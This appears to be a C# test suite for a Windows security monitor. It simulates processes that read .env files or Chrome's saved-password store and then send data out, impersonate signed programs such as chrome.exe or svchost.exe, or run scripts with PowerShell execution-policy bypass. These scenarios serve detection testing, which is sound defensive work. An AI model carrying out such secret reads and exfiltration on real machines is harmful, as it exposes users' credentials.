        Check("bait: the folder can still be renamed and deleted", !Directory.Exists(box) && !Directory.Exists(box + "2") && baitClock.ElapsedMilliseconds < 6000);
        lockGuard.Baits.Dispose();
    }

    // --- What a program did with your files, for its panel ---
    With((e, _) =>
    {
        var host = Start(e, 0, @"C:\Apps\launcher.exe");
        var web = Start(e, host, @"C:\Apps\Web\msedgewebview2.exe");
        var part = Start(e, web, @"C:\Apps\Web\msedgewebview2.exe");
        foreach (var p in new[] { web, part }) { e.OnSend(p, Out1, 443, 10); e.Read(p, docs + "same.txt"); }
        e.Read(part, @"C:\work\.env");
        e.Read(part, @"C:\work\other\.env");
        e.OnGuard(e.Find(part)!, @"D:\Work\a.txt", new GuardFolder { Path = @"D:\Work", Kill = false }, false);
        var id = e.Dots(new Dictionary<string, long>()).Single(d => d.Name == "msedgewebview2.exe").Id;
        var did = e.Touched(id);
        Check("panel: one file opened by two of its processes is one, secrets apart", did is { Personal: 1, Secrets: 1, Uncounted: false } && did.Since != null);
        e.Read(web, docs + "Work\\first.txt");
        e.Read(part, docs + "Work\\second.txt");
        var files = e.Touched(id);
        Check("panel: your files by folder, the fullest first", files.Personal == 3 && files.PersonalFolders.Count == 2 && files.PersonalFolders[0].Files == 2 && files.PersonalFolders[0].Folder.EndsWith("Work") && files.MoreFolders == 0);
        Check("panel: the last files by name, the newest first, one opened twice is one", files.PersonalLast.Select(f => f.File).SequenceEqual(new[] { "second.txt", "first.txt", "same.txt" }));
        for (var i = 0; i < 9; i++)
            e.Read(part, docs + $@"More{i}\a{i}.txt");
        var many = e.Touched(id);
        Check("panel: only a few folders and names are listed, the rest are counted", many.PersonalFolders.Count == 3 && many.MoreFolders == 8 && many.PersonalLast.Count == 5 && many.PersonalLast[0].File == "a8.txt");
        Check("panel: the passwords and keys it opened are named, one kind once", did.SecretNames.Count == 1 && did.SecretNames[0].Contains(".env"));
        Check("things: who opened passwords says which", e.SecretNames().Values.Single().Single().Contains(".env"));
        Check("panel: a shared part says which program uses it", did.Users.SequenceEqual(new[] { "launcher.exe" }));
        Check("panel: a guarded folder it entered is remembered", e.Find(part)!.Entered.Contains(@"D:\Work"));
        Check("panel: a folder no longer guarded is not listed", did.Guards == 0 && did.Entered.Count == 0);
        var search = Start(e, 0, windows + @"\System32\SearchIndexer.exe");
        e.OnSend(search, Out1, 443, 10);
        Check("panel: for one that reads for a living it says so", e.Touched(e.Dots(new Dictionary<string, long>()).Single(d => d.Name == "SearchIndexer.exe").Id).Uncounted);
    });

    // --- One signal for a program and the one that started it; two programs with one file name ---
    With((e, count) =>
    {
        const string host = @"C:\Apps\Host\bot.exe", code = @"C:\Users\Public\code\bot.exe";
        signedBy[host] = signedBy[code] = "Maker";
        var names = Labels.DescriptionOf;
        Labels.DescriptionOf = path => path == host ? "Bot" : "Bot Code";
        var app = Start(e, 0, host);
        var agent = Start(e, app, code);
        void Run(int app0, int agent0) { e.Read(Start(e, agent, @"C:\Apps\reader.exe"), @"C:\work\.env"); e.OnSend(agent, Out1, 443, agent0); e.OnSend(app, Out1, 443, app0); }
        Run(40_000, 80_000);
        Check("over the limit together: the signal names the nearest one", count("leak", Severity.Red) == 1 && (string)last!["image"]! == code);
        var told = Lang.Pick((string)last!["what"]!, "en");
        Check("and says who started it and what that one sent", told.StartsWith("Bot Code (bot.exe)") && told.Contains("Bot (bot.exe) → Bot Code (bot.exe)") && told.Contains("sent another 39 KB"));
        Run(0, 200_000);
        Run(200_000, 60_000);
        Check("the same again within the hour is not told by one after the other", count("leak", Severity.Red) == 1 && e.Find(agent)!.TreeRead == 2);
        var fresh = Start(e, agent, @"C:\Apps\new.exe");
        e.Read(fresh, @"C:\work\.env");
        e.OnSend(fresh, Out1, 443, 200_000);
        Check("a newly started program that does it alone is told", count("leak", Severity.Red) == 2 && (string)last!["process"]! == "new.exe");
        var dots = e.Dots(new Dictionary<string, long>());
        Check("signed programs with one file name go by their own names", dots.Any(d => d.Label == "Bot") && dots.Any(d => d.Label == "Bot Code") && dots.Single(d => d.Name == "new.exe").Label == null);
        const string fake = @"C:\Users\Public\fake\bot.exe";
        Labels.DescriptionOf = _ => "Bot";
        var labels = Labels.Apart(new[] { host, fake });
        Check("an unsigned one cannot take the name", labels[host] == "Bot" && labels[fake] == "bot.exe · fake");
        signedBy[fake] = "Other";
        Labels.DescriptionOf = names;
    });
    With((e, count) =>
    {
        var top = Start(e, 0, @"C:\Apps\top.exe");
        var child = Start(e, top, @"C:\Apps\child.exe");
        e.Read(child, @"C:\work\.env");
        e.OnSend(top, Out1, 443, 200_000);
        Check("the one above that sent it itself is still named", count("leak", Severity.Red) == 1 && (string)last!["process"]! == "top.exe");
    });

    // --- Leaks: watched again after the first signal ---
    With((e, count) =>
    {
        var p = Start(e, 0, @"C:\Apps\app.exe");
        void Take(string name) { for (var i = 0; i < 3; i++) e.Read(p, docs + name + i + ".txt"); e.OnSend(p, Out1, 443, 200_000); }
        Take("a");
        e.OnSend(p, Out1, 443, 900_000);
        Check("one red for one incident", count("leak", Severity.Red) == 1);
        Take("b");
        Check("no second red within the hour for more files", count("leak", Severity.Red) == 1);
        e.Read(p, @"C:\work\.env");
        // The signal itself would wait ten minutes behind an equal one, so look at the incident: closed means raised.
        e.OnSend(p, Out1, 443, 200_000);
        Check("a new kind of secret does not wait", e.Find(p)!.LeakSecrets.Count == 1 && e.Find(p)!.TreeRead == 0);
        Take("c");
        Check("later reads stay counted", e.Find(p)!.TreeRead == 3);
        e.Find(p)!.LeakAt = DateTime.Now.AddHours(-2);
        e.OnSend(p, Out1, 443, 1);
        Check("and are raised once the hour is over", e.Find(p)!.TreeRead == 0);
    });

    // --- Leaks across processes ---
    With((e, count) =>
    {
        var top = Start(e, 0, @"C:\Apps\agent-host.exe");
        var reader = Start(e, top, @"C:\Apps\reader.exe");
        e.Read(reader, @"C:\work\.env");
        e.Stopped(reader, DateTime.Now);
        e.Forget(DateTime.Now.AddMinutes(1));
        var sender = Start(e, top, @"C:\Apps\sender.exe");
        e.OnSend(sender, Out2, 443, 200_000);
        Check("one child reads and is long gone, another sends: red", count("leak", Severity.Red) == 1);
        var told = Lang.Pick((string)last!["what"]!, "en");
        Check("the signal says which child did what", told.Contains("• reader.exe – files opened: 1, sent nothing afterwards") &&
            told.Contains("• sender.exe – sent 195 KB, opened none of these files"));
        Check("what was told is taken off the parent too", e.Find(top)!.SentAfterBy.Count == 0 && e.Find(top)!.SentAfterTo.Count == 0);
        var second = Start(e, top, @"C:\Apps\second.exe");
        e.Read(second, @"C:\work\.env");
        e.OnSend(second, Out2, 443, 200_000);
        Check("the next script of the same program is not silent", count("leak", Severity.Red) == 2);
        Check("what was told is not told again by the parent", e.Find(top)!.TreeRead == 0);
    });

    // --- Exemptions: by the real program, not by its name ---
    With((e, count) =>
    {
        void Steal(string image) { var p = Start(e, 0, image); for (var i = 0; i < 3; i++) e.Read(p, docs + i + ".txt"); e.OnSend(p, Out1, 443, 200_000); }
        Steal(@"C:\Users\Public\OneDrive.exe");
        Steal(@"C:\Users\Public\dllhost.exe");
        Check("a fake OneDrive.exe and dllhost.exe are caught", count("leak", Severity.Red) == 2);
        Steal(windows + @"\System32\dllhost.exe");
        Check("the real dllhost.exe is still exempt", count("leak", Severity.Red) == 2);

        var fake = Start(e, 0, @"C:\Users\Public\chrome.exe");
        var login = @"C:\Users\x\AppData\Local\Google\Chrome\User Data\Default\Login Data";
        e.Read(fake, login);
        Check("a fake chrome.exe reading Chrome's passwords is red", count("secret", Severity.Red) == 1);
        signedBy[programs + @"\Google\Chrome\Application\chrome.exe"] = "Google LLC";
        e.Read(Start(e, 0, programs + @"\Google\Chrome\Application\chrome.exe"), login);
        Check("the real one is not", count("secret", Severity.Red) == 1);
    });

    signedBy[@"D:\sync\OneDrive.exe"] = "Microsoft Corporation";
    signedBy[@"D:\bad\OneDrive.exe"] = "Somebody Else Ltd";
    Check("OneDrive signed by Microsoft is genuine anywhere", Trust.Genuine(@"D:\sync\OneDrive.exe"));
    Check("OneDrive signed by another is not", !Trust.Genuine(@"D:\bad\OneDrive.exe"));
    Check("svchost.exe from Windows\\Temp or Tasks is not Windows", !Trust.Genuine(windows + @"\Temp\svchost.exe") && !Trust.Genuine(windows + @"\Tasks\svchost.exe"));
    Check("svchost.exe from System32 is", Trust.Genuine(windows + @"\System32\svchost.exe"));
    Check("a name without a path proves nothing", !Trust.Genuine("explorer.exe"));
    var guard = new Guard(() => new Config());
    Check("a fake explorer.exe may not enter a guarded folder", !guard.Allowed(new Proc { Image = @"C:\Users\Public\explorer.exe" }));
    Check("the real explorer.exe may", guard.Allowed(new Proc { Image = windows + @"\explorer.exe" }));
    Check("a path taken from the command line is not trusted", !guard.Allowed(new Proc { Image = windows + @"\explorer.exe", ImageGuessed = true }));
    var own = new Guard(() => new Config { GuardAllow = { "mytool.exe" } });
    Check("a name you added yourself still works", own.Allowed(new Proc { Image = @"D:\tools\mytool.exe" }));

    // --- UDP ---
    var ip1 = System.Net.IPAddress.Parse(Out1);
    With((e, count) =>
    {
        var p = Start(e, 0, @"C:\Apps\app.exe");
        for (var i = 0; i < 1000; i++) e.OnUdp(p, ip1, 443, 1200);
        e.Read(p, docs + "a.txt");
        e.FlushUdp();
        Check("UDP sent before the read is no leak", count("leak", Severity.Yellow) + count("leak", Severity.Red) == 0 && e.Find(p)!.TreeSent == 1_200_000);
        for (var i = 0; i < 200; i++) e.OnUdp(p, ip1, 443, 1200);
        e.FlushUdp();
        Check("UDP sent after it is", count("leak", Severity.Yellow) == 1);
        Check("every packet is counted once", e.Find(p)!.TreeSent == 1_440_000);
        Check("far fewer steps than packets", e.NetEvents < 100);
        var q = Start(e, 0, @"C:\Apps\other.exe");
        for (var i = 0; i < 3; i++) e.Read(q, docs + i + ".txt");
        for (var i = 0; i < 100; i++) e.OnUdp(q, ip1, 443, 1200);
        e.Stopped(q, DateTime.Now);
        Check("the last packets of a program that ended count too", count("leak", Severity.Red) == 1);
        var home = Start(e, 0, @"C:\Apps\home.exe");
        e.OnUdp(home, System.Net.IPAddress.Parse("239.255.255.250"), 1900, 5000);
        Check("calls to everyone on the home network are not sending out", e.Find(home)!.TreeSent == 0);
        e.Gone(x => x != p);
        Check("after a gap, ended programs are let go", e.Find(p) is null or { End: not null } && e.Find(home) is { End: null });
    });
    foreach (var x in new[] { "224.0.0.251", "239.1.2.3", "255.255.255.255", "ff02::fb", "::ffff:192.168.1.5", "172.20.1.1" })
        Check($"{x} is local", Rules.IsLocalAddress(x));
    foreach (var x in new[] { "223.5.5.5", "240.0.0.1", "8.8.8.8", "2606:4700::1111", "::ffff:8.8.8.8", "172.40.1.1" })
        Check($"{x} is not", !Rules.IsLocalAddress(x));

    // --- No memory left ---
    MemoryTests.Run(Check);
    LoadTests.Run(Check, signedBy);

    // --- Watching that was cut ---
    var quiet = new Silence();
    long clock = 0;
    bool Look(long events, bool running = true) => quiet.Look(events, running, clock += 10_000);
    var told = 0;
    for (var i = 0; i < 100; i++) if (Look(i)) told++;
    Check("a stream with events is alive", told == 0);
    for (var i = 0; i < 11; i++) if (Look(99)) told++;
    Check("a stream gone quiet is told once", told == 1);
    for (var i = 0; i < 100; i++) if (Look(99, running: false)) told++;
    Check("not while it is being started again", told == 1);
    quiet.Look(5, true, clock);
    clock += 8 * 3_600_000;
    Check("a computer that slept is not a cut stream", !Look(5) && !Look(6));

    // --- Changes that weaken the protection ---
    var core = new CoreService(new Options(NoEtw: true));
    System.Text.Json.Nodes.JsonObject Send(string op, object args, bool confirms = false) => System.Text.Json.Nodes.JsonNode.Parse(core.Api.Answer(
        System.Text.Json.JsonSerializer.Serialize(new { id = 1, op, lang = "en", args }), confirms))!.AsObject();
    bool Ok(System.Text.Json.Nodes.JsonObject r) => (bool)r["ok"]!;
    bool RuleOn() => !Config.Load().RulesOff.Contains("sweep");
    var off = Send("setRule", new { kind = "sweep", on = false });
    var ticket = (string?)off["ticket"];
    Check("turning a rule off waits", !Ok(off) && ticket != null && RuleOn());
    Check("the window cannot confirm it itself", !Ok(Send("confirm", new { ticket })) && RuleOn());
    Check("the confirming program can do nothing else", !Ok(Send("setRule", new { kind = "sweep", on = false }, true)) && RuleOn());
    Check("a wrong number changes nothing", !Ok(Send("confirm", new { ticket = "00" }, true)) && RuleOn());
    Check("confirmed, it is done", Ok(Send("confirm", new { ticket }, true)) && !RuleOn());
    Check("and the window hears it", Ok(Send("confirmed", new { ticket })));
    Check("turning it on needs nobody", Ok(Send("setRule", new { kind = "sweep", on = true })) && RuleOn());
    Check("a number works once", !Ok(Send("confirm", new { ticket }, true)) && RuleOn());
    var no = (string?)Send("setRule", new { kind = "sweep", on = false })["ticket"];
    Check("answered No: nothing changes, and it is said", ((string?)Send("confirmed", new { ticket = no })["error"])?.StartsWith("Not changed") == true && RuleOn());
    Check("and that number is gone", !Ok(Send("confirm", new { ticket = no }, true)) && RuleOn());
    var folder = Path.Combine(temp, "guarded");
    Directory.CreateDirectory(folder);
    Check("guarding a folder needs nobody", Ok(Send("addGuard", new { path = folder, kill = true })));
    foreach (var (op, with) in new (string, object)[] { ("removeGuard", new { path = folder }), ("pauseGuard", new { path = folder, minutes = 10 }), ("pauseGuard", new { path = folder, minutes = 0 }),
        ("setGuardKill", new { path = folder, kill = false }), ("allowGuard", new { path = folder, image = @"C:\Apps\a.exe" }), ("unblock", new { id = 1 }), ("startup.off", new { key = "service|x" }) })
        Check($"{op} waits", Send(op, with)["ticket"] != null);
    Check("resuming and stopping programs do not", Ok(Send("pauseGuard", new { path = folder, minutes = -1 })) && Ok(Send("setGuardKill", new { path = folder, kill = true })));
    Check("your own start-up entry does not", Send("startup.off", new { key = @"run|S-1-5-21-1-2-3-1001\Software\x|none" })["ticket"] == null);

    // --- What pops up ---
    string Pop(string kind, Severity s) => Notify.When(Config.Load(), kind, (long)s);
    Check("balanced to begin with", Pop("secret", Severity.Red) == "now" && Pop("listen", Severity.Yellow) == "later" && Pop("listen", Severity.Gray) == "no");
    Check("more notifications need nobody", Ok(Send("setNotify", new { value = "all" })) && Pop("listen", Severity.Yellow) == "now");
    var less = (string?)Send("setNotify", new { value = "red" })["ticket"];
    Check("fewer wait for Windows to ask", less != null && Pop("listen", Severity.Yellow) == "now");
    Check("confirmed, only red ones pop up", Ok(Send("confirm", new { ticket = less }, true)) && Pop("listen", Severity.Yellow) == "no" && Pop("listen", Severity.Red) == "now");
    Check("the rule itself stays on", !Config.Load().IsOff("listen"));
    Check("one rule can always pop up", Ok(Send("setNotifyRule", new { kind = "lan-device", value = "always" })) && Pop("lan-device", Severity.Yellow) == "now" && Pop("listen", Severity.Yellow) == "no");
    Check("silencing one waits, and so does taking that back", Send("setNotifyRule", new { kind = "secret", value = "never" })["ticket"] != null && Send("setNotifyRule", new { kind = "lan-device", value = "template" })["ticket"] != null);
    Check("that Messiah was stopped always pops up", !Ok(Send("setNotifyRule", new { kind = "messiah-stopped", value = "never" })) && Pop("messiah-stopped", Severity.Yellow) == "now" &&
        Notify.When(new Config { Notify = "red", NotifyRules = new() { ["messiah-stopped"] = "never" } }, "messiah-stopped", 1) == "now");
    Check("a wrong choice is refused", !Ok(Send("setNotify", new { value = "none" })) && !Ok(Send("setNotifyRule", new { kind = "nothing", value = "always" })) && Notify.Mode(new Config { Notify = "none" }) == "balanced");
    var noon = new DateTime(2026, 12, 25, 12, 0, 0);
    var week = Notify.Count(new Config(), new[] { (noon, "listen", 1L), (noon.AddMinutes(5), "dns", 1L), (noon.AddHours(2), "dns", 1L), (noon, "secret", 2L) });
    Check("the numbers under the templates", week["red"] == 1 && week["balanced"] == 3 && week["all"] == 4);
    core.Dispose();
    {
        var popups = new Popups();
        const long Min = 60_000;
        Popups.Item[] Of(params (long Id, long Severity, string When)[] a) => a.Select(x => new Popups.Item(x.Id, x.Severity, x.When, "t" + x.Id, "")).ToArray();
        Check("the first yellow one pops up at once", popups.Next(Of((1, 1, "later")), 0)?.Top.Id == 1);
        Check("the next ones wait", popups.Next(Of((2, 1, "later")), 5 * Min) == null && popups.Next(Of((3, 1, "later")), 30 * Min) == null);
        Check("a red one does not", popups.Next(Of((4, 1, "later"), (5, 2, "now")), 59 * Min + 30_000) is { Count: 1, Top.Id: 5 });
        Check("nor is it covered a moment later", popups.Next(Of(), 60 * Min + 5_000) == null);
        Check("after the hour they come together", popups.Next(Of(), 61 * Min) is { Count: 3, Top.Id: 4 } && popups.Next(Of(), 200 * Min) == null);
        Check("not chosen: nothing", popups.Next(Of((6, 1, "no")), 300 * Min) == null);
        popups.Next(Of((7, 1, "later")), 400 * Min); popups.Next(Of((8, 1, "later")), 401 * Min); popups.Clear();
        Check("what you have seen in the window does not pop up later", popups.Next(Of(), 500 * Min) == null);

        (string Title, string Line, string By, string More) Say(string what, string process = "find.exe", int n = 1, bool en = false, string title = "find.exe влезе в защитена папка") =>
            PopupWords.Words(new(new(1, 2, "now", title, what, "guard", process), n), en);
        Check("who, what, and who is behind it", Say("explorer.exe → claude.exe → bash.exe → find.exe отвори D:\\Work\\a. Процесът е спрян.\nОще.") is ("find.exe влезе в защитена папка", "Отвори D:\\Work\\a. Процесът е спрян.", "пуснат от claude.exe", ""));
        Check("started by you: nobody is behind it", Say("svchost.exe → explorer.exe → find.exe opened x", en: true) is ("find.exe влезе в защитена папка", "Opened x", "", ""));
        Check("without a chain", Say("messiah.test вече води към 127.0.0.1.", "").Line == "Messiah.test вече води към 127.0.0.1." && Say("", "").Line == "");
        Check("the program is named once", Say(@"C:\Program Files\Some App\find.exe включи микрофона.").Line == "Включи микрофона." && Say(@"Програма извън Program Files (C:\a\find.exe ) пусна x").Line.StartsWith("Програма") &&
            Say("find.exe и програмите, пуснати от него, отвориха 2 твои файла.").Line == "Отвориха 2 твои файла.");
        Check("several", Say("x", n: 3).More == "и още 2" && Say("a.exe → find.exe x", n: 3, en: true) is { More: "and 2 more", By: "started by a.exe" });
        Check("never long", Say(new string('y', 900), title: new string('x', 400)) is var w && w.Title.Length <= 120 && w.Line.Length <= 160);
        string Colour(long severity, string kind) => PopupWords.Level(new(1, severity, "now", "", "", kind));
        Check("the colour says how urgent", Colour(2, "camera") == "now" && Colour(1, "camera") == "info" && Colour(1, "autorun") == "later");
    }

    // --- Your sites: what leaked, without asking for a password ---
    using (var store = new Store(Path.Combine(temp, "sites.db")))
    {
        string Leak(string name, string domain, string classes = "\"Passwords\",\"Email addresses\",\"Genders\"", string more = "") =>
            $"{{\"Name\":\"{name}\",\"Title\":\"{name} Inc\",\"Domain\":\"{domain}\",\"BreachDate\":\"2024-05-12\",\"DataClasses\":[{classes}],\"IsVerified\":true{more}}}";
        System.Text.Json.Nodes.JsonArray Mine() => System.Text.Json.JsonSerializer.SerializeToNode(Sites.State(store, false))!["Sites"]!.AsArray();
        Check("the name of a site, however it is typed", new[] { "Example.com", " https://www.example.com/login?x=1 ", "me@example.com", "example.com:443" }.All(s => Sites.Clean(s) == "example.com") && Sites.Clean("поща.бг") == "поща.бг");
        Check("what is not a site", new[] { "", "example", "..", "a b.com", "1.2.3.4", "<b>.com", ".com" }.All(s => Sites.Clean(s) == null));
        Check("a part of a site is the site, a like name is not", Sites.Same("mail.example.com", "example.com") && Sites.Same("example.com", "forum.example.com") && !Sites.Same("badexample.com", "example.com"));

        Sites.Add(store, "early.test"); // before there is any list
        Sites.Install("[" + string.Join(",", Leak("Early", "early.test"), Leak("Shop", "shop.test"), Leak("Phones", "phones.test", "\"Phone numbers\""), Leak("Fake", "fake.test", more: ",\"IsFabricated\":true"), Leak("Spam", "spam.test", more: ",\"IsSpamList\":true"), Leak("NoSite", "")) + "]", least: 3);
        Sites.Add(store, "www.shop.test"); Sites.Add(store, "shop.test"); Sites.Add(store, "calm.test");
        Check("each site once, the leaked first", Mine().Select(m => (string)m!["Domain"]!).SequenceEqual(new[] { "early.test", "shop.test", "calm.test" }));
        Check("what leaked, only what matters", Mine()[1]!["Leaks"]![0]!["Lost"]!.AsArray().Select(x => (string)x!).SequenceEqual(new[] { "password", "mail" }));
        Check("what is known already is no signal", Sites.News(store).Count == 0);
        Sites.Done(store, "shop.test", true);
        Check("you changed the password", (bool)Mine().Single(m => (string)m!["Domain"]! == "shop.test")!["Done"]!);
        string Second() => "[" + string.Join(",", Leak("Early", "early.test"), Leak("Shop", "shop.test"), Leak("Shop2", "shop.test"), Leak("Calm", "eu.calm.test", "\"Phone numbers\""), Leak("Other", "other.test")) + "]";
        Sites.Install(Second(), least: 3);
        var news = Sites.News(store);
        Check("a new leak of your sites is told, once, others are not", news.Count == 2 && Sites.News(store).Count == 0 && news.All(n => n is { Kind: "site-leak", Severity: Severity.Yellow }));
        Check("it says to change the password only when passwords leaked", news.Single(n => n.Key.Contains("|shop.test|")).Todo.Contains("Смени") && !news.Single(n => n.Key.Contains("|calm.test|")).Todo.Contains("Смени"));
        Check("a later leak waits for you again", !(bool)Mine().Single(m => (string)m!["Domain"]! == "shop.test")!["Done"]!);
        Sites.Remove(store, "shop.test");
        Check("removed", Mine().Count == 2);
        Check("a list cut short is not taken", Throws(() => Sites.Install("[" + Leak("One", "one.test") + "]")) && Throws(() => Sites.Install("<html>")) && Mine()[0]!["Leaks"]!.AsArray().Count == 1);
        Check("nothing to say about an unknown name", Throws(() => Sites.Add(store, "my secret password")));
        static bool Throws(Action a) { try { a(); return false; } catch { return true; } }
    }

    // --- Your e-mail address: asked about only when you say so ---
    {
        var asked = new List<string>();
        string Leak(string name, string site, string lost, string year = "2024") => $"{{\"breach\":\"{name}\",\"domain\":\"{site}\",\"xposed_date\":\"{year}\",\"verified\":\"Yes\",\"xposed_data\":\"{lost}\"}}";
        string Found(params string[] leaks) => "{\"BreachesSummary\":{\"site\":\"x\"},\"ExposedBreaches\":{\"breaches_details\":[" + string.Join(",", leaks) + "]}}";
        const string None = "{\"BreachMetrics\":null,\"BreachesSummary\":{\"site\":\"\"},\"ExposedBreaches\":null}";
        var old = Leak("Old", "old.test", "Email addresses;Genders", "unknown"); var shop = Leak("Shop", "shop.test", "Email addresses;Passwords");
        (System.Net.HttpStatusCode, string) reply = (System.Net.HttpStatusCode.OK, Found(old, shop));
        var (real, bin) = (Mails.Ask, Path.Combine(temp, "mails.bin"));
        Mails.Ask = a => { asked.Add(a); return reply; };
        try
        {
            Check("an address, tidied", Mails.Clean("  Me.You+x@Mail.Example.com ") == "me.you+x@mail.example.com" && Mails.Clean("me@x.com") == "me@x.com");
            Check("what is not an address", new[] { "", "me", "me@", "@example.com", "a@b", "a b@example.com", "a@b@example.com", "a/b@example.com", "my secret password" }.All(s => Mails.Clean(s) == null));
            var a1 = Mails.Read(System.Net.HttpStatusCode.OK, Found(old, shop));
            Check("the leak with a password first, an unknown date is empty", a1.State == "leaked" && a1.Leaks[0] is { Site: "shop.test", Date: "2024" } && a1.Leaks[1].Date == "" && a1.Leaks[1].Lost.SequenceEqual(new[] { "mail" }));
            Check("clean only when the service says so", Mails.Read(System.Net.HttpStatusCode.OK, None).State == "clean" && Mails.Read(System.Net.HttpStatusCode.NotFound, "{\"detail\":\"Not found\"}").State == "failed"
                && new[] { "", "{}", "<html>", "[]", "{\"Error\":\"Server\"}", "{\"ExposedBreaches\":null}", "{\"ExposedBreaches\":{}}", Found() }.All(b => Mails.Read(System.Net.HttpStatusCode.OK, b).State == "failed")
                && Mails.Read(System.Net.HttpStatusCode.BadGateway, None).State == "failed" && Mails.Read(System.Net.HttpStatusCode.TooManyRequests, "").State == "busy");
            Mails.Check("me@example.com", remember: false);
            Check("asked once, not remembered", asked.SequenceEqual(new[] { "me@example.com" }) && !File.Exists(bin));
            Mails.Check("me@example.com", remember: true); Mails.Reopen();
            Check("remembered after a restart, and not readable on the disk", System.Text.Json.JsonSerializer.Serialize(Mails.State()).Contains("me@example.com") && !System.Text.Encoding.UTF8.GetString(File.ReadAllBytes(bin)).Contains("example"));
            var now = DateTime.Now;
            var k = new Mails.Kept { At = now.AddHours(-25), Tried = now.AddHours(-25) };
            Check("once a day, after a failure every three hours", Mails.Due(k, now) && !Mails.Due(new() { At = now.AddHours(-2), Tried = now.AddHours(-2) }, now) && !Mails.Due(new() { At = now.AddHours(-30), Tried = now.AddHours(-1) }, now));
            Check("nothing new, no signal", Mails.Again("me@example.com", now) == null);
            reply = (System.Net.HttpStatusCode.OK, None); Mails.Again("me@example.com", now); reply = (System.Net.HttpStatusCode.OK, Found(old, shop));
            Check("gone and back is not news", Mails.Again("me@example.com", now) == null);
            reply = (System.Net.HttpStatusCode.OK, Found(old, shop, Leak("New", "new.test", "Email addresses;Phone numbers")));
            var s = Mails.Again("me@example.com", now);
            Check("a new leak is told once", s is { Kind: "mail-leak", Severity: Severity.Yellow } && s.Title.Contains("new.test") && !s.Todo.Contains("Смени") && Mails.Again("me@example.com", now) == null);
            Check("the whole address is not in the signal", s != null && !(s.Title + s.What + s.Key).Contains("me@example.com") && s.What.Contains("@example.com"));
            Mails.Ask = _ => throw new System.Net.Http.HttpRequestException("no internet");
            Check("without internet it does not say clean", System.Text.Json.JsonSerializer.Serialize(Mails.Check("me@example.com", false)).Contains("\"State\":\"failed\""));
            Mails.Forget("me@example.com");
            Check("forgotten, the file too", !File.Exists(bin) && Mails.Again("me@example.com", now) == null);
        }
        finally { Mails.Ask = real; }
    }

    // --- "This is normal" for programs that run scripts ---
    string Id(string command, string image = @"C:\Py\python.exe") => ScriptId.Key(image, command, 1, default);
    Check("another script is another thing", Id(@"python.exe C:\a\one.py") != Id(@"python.exe C:\a\two.py"));
    Check("the script's own arguments do not matter", Id(@"python.exe -u C:\a\one.py --day 1") == Id(@"python.exe -u ""C:\a\one.py"" --day 2"));
    Check("code in the command: only the same code", Id("python.exe -c \"print(1)\"") != Id("python.exe -c \"print(2)\"") && Id("python.exe -c \"print(1)\"") == Id("\"C:\\Py\\python.exe\" -c \"print(1)\""));
    Check("python -Ic is code too", Id("python -Ic aaa x.py") != Id("python -Ic bbb x.py"));
    Check("a module is a script", Id("python -m http.server 80") == Id("python -m http.server 81") && Id("python -m http.server") != Id("python -m pip"));
    Check("python -X does not hide the script", Id("python -X utf8 a.py") != Id("python -X utf8 b.py"));
    Check("python3.12.exe counts as python", Id("x a.py", @"C:\Py\python3.12.exe") != Id("x b.py", @"C:\Py\python3.12.exe"));
    const string Node = @"C:\n\node.exe", Posh = @"C:\p\powershell.exe";
    Check("node: what is loaded before the script counts", Id("node -r bad.js good.js", Node) != Id("node good.js", Node) && Id("node -r a.js b.js", Node) != Id("node -r a.js c.js", Node));
    Check("node: same script", Id("node good.js 1", Node) == Id("node good.js 2", Node));
    Check("powershell -File", Id("powershell -NoProfile -ExecutionPolicy Bypass -File a.ps1 1", Posh) == Id("powershell -NoProfile -ExecutionPolicy Bypass -File a.ps1 2", Posh));
    Check("powershell -Command is the whole command", Id("powershell -Command a -File x 1", Posh) != Id("powershell -Command b -File x 1", Posh) && Id("powershell -Command a -File x 1", Posh) != Id("powershell -Command a -File x 2", Posh));
    Check("cmd is the whole command", Id("cmd /c a.bat & b", @"C:\w\cmd.exe") != Id("cmd /c a.bat & c", @"C:\w\cmd.exe"));
    Check("a command nobody could read is not every command", ScriptId.Key(@"C:\Py\python.exe", "", 1, default) != ScriptId.Key(@"C:\Py\python.exe", "", 2, default));
    Check("other programs stay as they were", Id("app.exe a b", @"C:\Apps\App.exe") == @"c:\apps\app.exe");
    With((e, count) =>
    {
        int Script(string name) { var p = Start(e, 0, @"C:\Py\python.exe", "python.exe " + name); for (var i = 0; i < 3; i++) e.Read(p, docs + i + ".txt"); e.OnSend(p, Out1, 443, 200_000); return p; }
        Script("good.py");
        e.Normal((string)last!["key"]!);
        Script("good.py");
        Check("a script marked normal is quiet", count("leak", Severity.Red) == 1);
        Script("other.py");
        Check("another script of the same python is not", count("leak", Severity.Red) == 2);
    });

    // --- A Windows upgrade ---
    {
        var store = new Store(Path.Combine(temp, "upgrade.db"));
        var bus = new SignalBus(store, () => new Config { LearningDays = 0 });
        var shelf = new Shelf(bus);
        int Count(Severity sev, string kind = "autorun") => store.Signals(0, 0, 500, 0, true).Count(s => (string)s["kind"]! == kind && (long)s["severity"]! == (long)sev);
        store.SetState("windowsBuild", "26200");
        for (var i = 0; i < 100; i++) shelf.Now["task" + i] = "run " + i;
        shelf.Tick(store);
        shelf.Now.Remove("task0"); shelf.Tick(store); shelf.Now["task0"] = "run 0"; shelf.Tick(store);
        Check("on a normal day an entry that comes back is news", Count(Severity.Yellow) == 1);
        bus.Upgrade.Begin(26200, DateTime.Now);
        Check("the same build is no upgrade", !bus.Upgrade.Active(DateTime.Now));
        bus.Upgrade.Begin(26300, DateTime.Now);
        var before = new Dictionary<string, string>(shelf.Now);
        shelf.Now.Clear(); shelf.Tick(store);
        shelf = new Shelf(bus); // the computer restarted in the middle
        foreach (var (k, v) in before) shelf.Now[k] = v;
        shelf.Now["task5"] = "something else"; shelf.Now["fresh"] = "new"; shelf.Now["bad"] = "RED";
        shelf.Tick(store);
        Check("what came back the same is not news, the rest is gray", Count(Severity.Yellow) == 1 && Count(Severity.Gray) == 2);
        Check("red stays red", Count(Severity.Red) == 1);
        Check("the common signal waits for quiet", bus.Upgrade.Summary(DateTime.Now) == null);
        var sum = bus.Upgrade.Summary(DateTime.Now.AddMinutes(6));
        Check("then it tells all of it", sum is { Severity: Severity.Yellow } && Lang.Pick(sum.What, "en").Contains("as they were: 99. New or changed: 2.") && sum.What.Contains("fresh"));
        Check("once", bus.Upgrade.Summary(DateTime.Now.AddMinutes(12)) == null);
        Check("and it ends after an hour", !bus.Upgrade.Active(DateTime.Now.AddMinutes(61)));
        store.Dispose();
    }
    // --- After a restart: the guard is there before anyone signs in ---
    {
        var store = new Store(Path.Combine(temp, "signin.db"));
